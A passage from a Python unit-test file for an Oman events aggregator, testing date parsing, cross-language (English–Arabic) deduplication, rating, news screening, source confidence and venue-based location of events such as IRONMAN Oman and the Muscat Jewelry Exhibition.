        self.assertEqual(news.pick_dates("Muscat, 29 November 2026 (ONA) --- The authority will organise a conference "
                                         "from 7 to 9 December 2026.", pub, pub), (D(2026, 12, 7), D(2026, 12, 9)))

    def test_new_years_eve_at_two_hotels_stay_apart(self):
        a = ev("New Year's Eve at Kempinski Hotel Muscat", D(2026, 12, 31), city="Muscat", tier="B", source="hotels")
        b = ev("New Year's Eve at Al Bustan Palace, a Ritz-Carlton Hotel", D(2026, 12, 31), city="Muscat", tier="B", source="hotels")
        self.assertEqual(len(model.dedupe([a, b])), 2)

    def test_trade_show_at_a_real_venue_kept(self):
        self.assertFalse(model.excluded(ev("Light Oman", D(2027, 1, 10), end=D(2027, 1, 12),
                                           venue="Oman Convention & Exhibition Centre", tier="C", description="x" * 200), RULES))

    def test_more_cross_language_pairs(self):
        aliases, places = CFG["news"]["venue_aliases"], CFG["places"]
        en = ev("3rd Royal Hospital International Congress", D(2026, 12, 13), end=D(2026, 12, 17),
                venue="Oman Convention & Exhibition Centre", tier="D", source="news:observer-local")
        ar = ev("الكونجرس الطبي للمستشفى السلطاني", D(2026, 12, 13), end=D(2026, 12, 17),
                venue="Oman Convention & Exhibition Centre", tier="D", source="news:omandaily")
        self.assertEqual(len(model.dedupe([en, ar], aliases, places)), 1)
        en = ev("Symposium to explore Al Awabi’s historical legacy", D(2026, 12, 1), end=D(2026, 12, 2), tier="D", source="news:observer-local")
        ar = ev("ندوة العوابي عبر التاريخ", D(2026, 12, 1), tier="D", source="news:alroya")
        [one] = model.dedupe([en, ar], aliases, places)
        self.assertEqual((one.start, one.end), (D(2026, 12, 1), D(2026, 12, 2)))

    def test_big_events_rate_higher(self):
        aliases = CFG["news"]["venue_aliases"]
        ironman = ev("Experience Oman IRONMAN Oman", D(2026, 12, 5), venue="Qurum Beach", tier="B",
                     sources=["experience-oman", "news:ona-sport", "news:observer-sports", "allevents-muscat"])
        self.assertIn(model.rate(ironman, RULES, aliases)[1], ("Medium", "High"))
        mijex = ev("The 15th Muscat International Jewelry Exhibition", D(2026, 12, 3), end=D(2026, 12, 7), venue="OCEC",
                   tier="A", sources=["venue:OCEC", "experience-oman"])
        self.assertIn(model.rate(mijex, RULES, aliases)[1], ("Medium", "High"))
        # a one-source talk with no size signal stays where its topic puts it
        talk = ev("Book talk", D(2026, 12, 4), tier="D", sources=["news:alroya"])
        self.assertEqual(model.rate(talk, RULES, aliases)[1], "Low")

    def test_more_countries_screened(self):
        from radar import news
        self.assertEqual(news.screen("6 لاعبين يمثلون منتخبنا المدرسي في الجمنزياد العالمي بالبرازيل", "العُمانية: يشارك المنتخب في بطولة الجمنزياد",
                                     "ar", CFG["news"]), "abroad")

    def test_two_papers_confirm_a_news_event(self):
        two = ev("Muscat Theatre Festival", D(2027, 1, 17), end=D(2027, 1, 24), tier="D",
                 sources=["news:ona-en", "news:timesofoman"], tiers=["D"])
        two.confidence = model.confidence(two)
        self.assertEqual(model.status(two, D(2026, 12, 1), 60, 40), "Upcoming")
        one = ev("Hamra Al Duru festival", D(2026, 12, 12), tier="D", sources=["news:alroya", "news:alroya"], tiers=["D"])
        one.confidence = model.confidence(one)
        self.assertNotEqual(model.status(one, D(2026, 12, 1), 60, 40), "Upcoming")
        sections = ev("X", D(2026, 12, 12), tier="D", sources=["news:ona-en", "news:ona-sport"], tiers=["D"])
        sections.confidence = model.confidence(sections)
        self.assertNotEqual(model.status(sections, D(2026, 12, 1), 60, 40), "Upcoming")   # one paper, two sections

    def test_venue_wins_over_description_for_the_city(self):
        e = ev("Experience Oman IRONMAN Oman", D(2026, 12, 5), venue="Qurum Beach (Shatti Al Qurum), Muscat",
               description="The bike course runs to Barka and back")
        [out] = model.locate([e], CFG["places"])
        self.assertEqual(out.city, "Qurum")

    def test_state_news_agency_is_an_official_source(self):
        ona = [f for f in CFG["news"]["feeds"] if f["name"].startswith("ona-")]
        self.assertTrue(ona and all(f.get("tier") == "B" for f in ona))
        e = ev("مهرجان حمراء الدروع", D(2026, 12, 12), tier="B", sources=["news:ona-dhahirah"], tiers=["B"])
        e.confidence = model.confidence(e)
        self.assertEqual(model.status(e, D(2026, 12, 1), 60, 40), "Upcoming")
        paper = ev("مهرجان حمراء الدروع", D(2026, 12, 12), tier="D", sources=["news:alroya"], tiers=["D"])
        paper.confidence = model.confidence(paper)
        self.assertNotEqual(model.status(paper, D(2026, 12, 1), 60, 40), "Upcoming")
